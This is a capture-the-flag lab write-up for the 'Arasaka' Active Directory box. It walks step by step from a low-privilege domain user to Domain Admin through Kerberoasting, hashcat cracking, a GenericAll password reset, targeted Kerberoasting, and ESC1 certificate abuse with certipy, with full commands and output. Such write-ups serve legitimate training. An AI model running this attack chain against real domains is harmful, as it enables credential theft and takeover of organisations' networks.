---
source: Hack Smarter
title: Arasaka
difficulty: easy
tags: Active Directory, Bloodhound, Kerberoast, ADCS
summary:
target: https://www.hacksmarter.org/courses/f618f837-3060-40a3-81cf-31beeaadf37a/take
platform: https://www.hacksmarter.org/
---
! You are a member of the Hack Smarter Red Team. This penetration test will operate under an assumed breach scenario, starting with valid credentials for a standard domain user, faraday. The primary goal is to simulate a realistic attack, identifying and exploiting vulnerabilities to escalate privileges from a standard user to a Domain Administrator.

## [01] Port Scan and Service Discovery

```term
$ nmap -p- -sC -sV -vv --max-retries=0 -oN scans/nmap_all_tcp.txt 10.1.98.101

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-03 01:24:38Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
!!| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
!!| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
!!| ssl-cert: Subject: commonName=DC01.hacksmarter.local
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: HACKSMARTER
|   NetBIOS_Domain_Name: HACKSMARTER
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hacksmarter.local
|   DNS_Computer_Name: DC01.hacksmarter.local
|   DNS_Tree_Name: hacksmarter.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-03T01:25:27+00:00
|_ssl-date: 2026-12-03T01:26:07+00:00; -2s from scanner time.
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
!!| Issuer: commonName=DC01.hacksmarter.local
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
--snip--
```

Looking at the port scan, nothing out of the normal jumps out. We can start by going through our Active Directory checklist.

## [02] Verifying Initial Credentials and Gathering Bloodhound Data

We are given an initial set of credentials to start the engagement. First, let's verify the credentials are valid.
```bash
$ nxc smb 10.1.98.101 -u 'faraday' -p 'xxxxxxxx' --shares

SMB         10.1.98.101     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.98.101     445    DC01             [+] hacksmarter.local\faraday:xxxxxxxx 
SMB         10.1.98.101     445    DC01             [*] Enumerated shares
SMB         10.1.98.101     445    DC01             Share           Permissions            Remark
SMB         10.1.98.101     445    DC01             -----           -----------            ------
SMB         10.1.98.101     445    DC01             ADMIN$                                 Remote Admin
SMB         10.1.98.101     445    DC01             C$                                     Default share
SMB         10.1.98.101     445    DC01             IPC$            READ                   Remote IPC
SMB         10.1.98.101     445    DC01             NETLOGON        READ                   Logon server share 
SMB         10.1.98.101     445    DC01             SYSVOL          READ                   Logon server share 
```

The credentials are valid, so let's continue. We can attempt to grab all the users.

```bash
$ nxc smb 10.1.98.101 -u 'faraday' -p 'xxxxxxxx' --users-export users.txt

SMB         10.1.98.101     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.98.101     445    DC01             [+] hacksmarter.local\faraday:xxxxxxxx
SMB         10.1.98.101     445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.1.98.101     445    DC01             Administrator                 2025-09-18 22:40:20 0       Built-in account for administering the computer/domain 
SMB         10.1.98.101     445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.1.98.101     445    DC01             krbtgt                        2025-09-21 02:51:44 0       Key Distribution Center Service Account 
SMB         10.1.98.101     445    DC01             Goro                          2025-09-21 15:00:31 0       Loyal to a fault 
SMB         10.1.98.101     445    DC01             alt.svc                       2025-09-21 15:07:42 0       Trapped for eternity 
SMB         10.1.98.101     445    DC01             Yorinobu                      2025-09-21 15:12:44 0        
SMB         10.1.98.101     445    DC01             Hanako                        2025-09-21 14:59:03 0       Waiting at embers 
SMB         10.1.98.101     445    DC01             Faraday                       2025-09-21 15:06:45 0        
SMB         10.1.98.101     445    DC01             Smasher                       2025-09-21 15:01:20 0        
SMB         10.1.98.101     445    DC01             Soulkiller.svc                2025-09-21 15:30:13 0       Certificate managment for soulkiller AI 
SMB         10.1.98.101     445    DC01             Hellman                       2025-09-21 15:04:19 0        
SMB         10.1.98.101     445    DC01             kei.svc                       2025-09-21 15:05:16 0       Trapped for eternity 
SMB         10.1.98.101     445    DC01             Silverhand.svc                2025-09-21 15:03:10 0       Trapped for eternity 
SMB         10.1.98.101     445    DC01             Oda                           2025-09-21 15:02:14 0        
SMB         10.1.98.101     445    DC01             the_emperor                   2025-11-06 17:19:03 0        
SMB         10.1.98.101     445    DC01             [*] Enumerated 15 local users: HACKSMARTER
SMB         10.1.98.101     445    DC01             [*] Writing 15 local users to users.txt
```

We got a list of 15 users. One of those users stands out, `Soulkiller.svc` as it hints at a certificate service. We will keep ADCS on the back burner and continue enumerating for now. Since we have credentials, we can also gather Bloodhound data as we continue digging.
```bash
$ sudo python3 bloodhound.py -c all -d hacksmarter.local -u 'faraday' -p 'xxxxxxxx' -dc DC01.hacksmarter.local -ns 10.1.98.101
```

## [03] Finding Kerberoastable Users

Now that our Bloodhound data is finished, we can upload it and begin inspecting our current user. faraday does not appear to have anything of value, however when we run the `All Kerberoastable users` query, we get a hit on `alt.svc`. Looking further into alt.svc, we can see that account has `GenericAll` over the `yorinobu` user.
![alt.svc --GenericAll--> yorinobu](./images/alt_yorin.png)

GenericAll gives us the ability to reset the target users password. But first, we need to kerberoast the alt.svc account.

```bash
$ impacket-GetUserSPNs -request -dc-ip 10.1.98.101 'hacksmarter.local/faraday:xxxxxxxx'
```
And we get a hash! We can save that to a file and attempt to crack it with hashcat.
```bash
$ hashcat -a 0 -m 13100 alt_svc.hash /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting

$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*$6938d2d45352214588c8a790f08a2550$:xxxxxxxx
```
Now that we have the password to alt.svc, we can use `bloodyad` to reset the password for yorinobu.
```bash
$ bloodyad --host DC01.hacksmarter.local -d hacksmarter.local -u 'alt.svc' -p 'xxxxxxxx' set password yorinobu 'xxxxxxxx'
[+] Password changed successfully! 
```

We can verify the password reset with nxc. Now that we have control over two more users, looking at yorinobu, we can see we have `GenericWrite` over the `soulkiller.svc` account. We can use a similar approach to compromise the account as we did previously. This time we will perform a targeted kerberoast attack. The difference here is we have the ability to write attributes.
![yorinobu --GenericWrite--> soulkiller.svc](./images/yorin_soul.png)

```bash
$ sudo /opt/targetedKerberoast/targetedKerberoast.py -v -d 'hacksmarter.local' -u 'yorinobu' -p 'xxxxxxxx'
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Printing hash for (alt.svc)
[VERBOSE] SPN added successfully for (Soulkiller.svc)
[+] Printing hash for (Soulkiller.svc)
$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$df801d15c1c8d498e14c324270537a8e$
```

We can perform the same hashcat attack to crack the password.

```bash
$ hashcat -a 0 -m 13100 soulkiller.hash /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting

$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$df801d15c1c8d498e14c324270537a8e$:xxxxxxxx
```

## [04] Exploiting ESC1 to Gain Administrator Access

Remembering from our user enumeration, soulkiller.svc was a certificate manager. We also saw in the nmap scan the certificate authority. We can now check for vulnerable templates with `certipy`.

```bash
$ certipy-ad find -u 'soulkiller.svc@hacksmarter.local' -p 'xxxxxxxx' -dc-ip 10.1.98.101 -stdout

 Template Name                       : AI_Takeover
    Display Name                        : AI_Takeover
    Certificate Authorities             : hacksmarter-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-21T16:16:36+00:00
    Template Last Modified              : 2025-09-21T16:16:36+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : HACKSMARTER.LOCAL\Soulkiller.svc
                                          HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : HACKSMARTER.LOCAL\Administrator
        Full Control Principals         : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Owner Principals          : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Dacl Principals           : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
        Write Property Enroll           : HACKSMARTER.LOCAL\Domain Admins
                                          HACKSMARTER.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : HACKSMARTER.LOCAL\Soulkiller.svc
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
```

We see the `AI_Takeover` template is vulnerable to ESC1. We can also find the enrollment rights include the soulkiller.svc account, which we now own. There is a great article [here](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation) that walks you through step by step how to exploit this.

First, we need to find a user to impersonate. Looking back at Bloodhound, `the_emperor` account stands out. 
![Domain admins.](./images/admins.png)

Now we can request a certificate for the specified user.
```bash
$ certipy-ad req \
    -u 'soulkiller.svc' -p 'xxxxxxxx' \
    -dc-ip '10.1.98.101' -target 'DC01.hacksmarter.local' \
    -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' \
    -upn 'the_emperor@hacksmarter.local'                   
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 4
[*] Successfully requested certificate
[*] Got certificate with UPN 'the_emperor@hacksmarter.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'the_emperor.pfx'
[*] Wrote certificate and private key to 'the_emperor.pfx'
```

Now request the hash.

```bash
$ certipy-ad auth -pfx the_emperor.pfx -dc-ip '10.1.98.101'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'the_emperor@hacksmarter.local'
[*] Using principal: 'the_emperor@hacksmarter.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'the_emperor.ccache'
[*] Wrote credential cache to 'the_emperor.ccache'
[*] Trying to retrieve NT hash for 'the_emperor'
[*] Got hash for 'the_emperor@hacksmarter.local': aad3b435b51404eeaad3b435b51404ee:xxxxxxxx 
```

Now verify the hash works and we have compromised the domain.

```bash
nxc smb DC01.hacksmarter.local -u 'the_emperor' -H xxxxxxxx
SMB         10.1.98.101     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.98.101     445    DC01             [+] hacksmarter.local\the_emperor:xxxxxxxx (Pwn3d!)
```
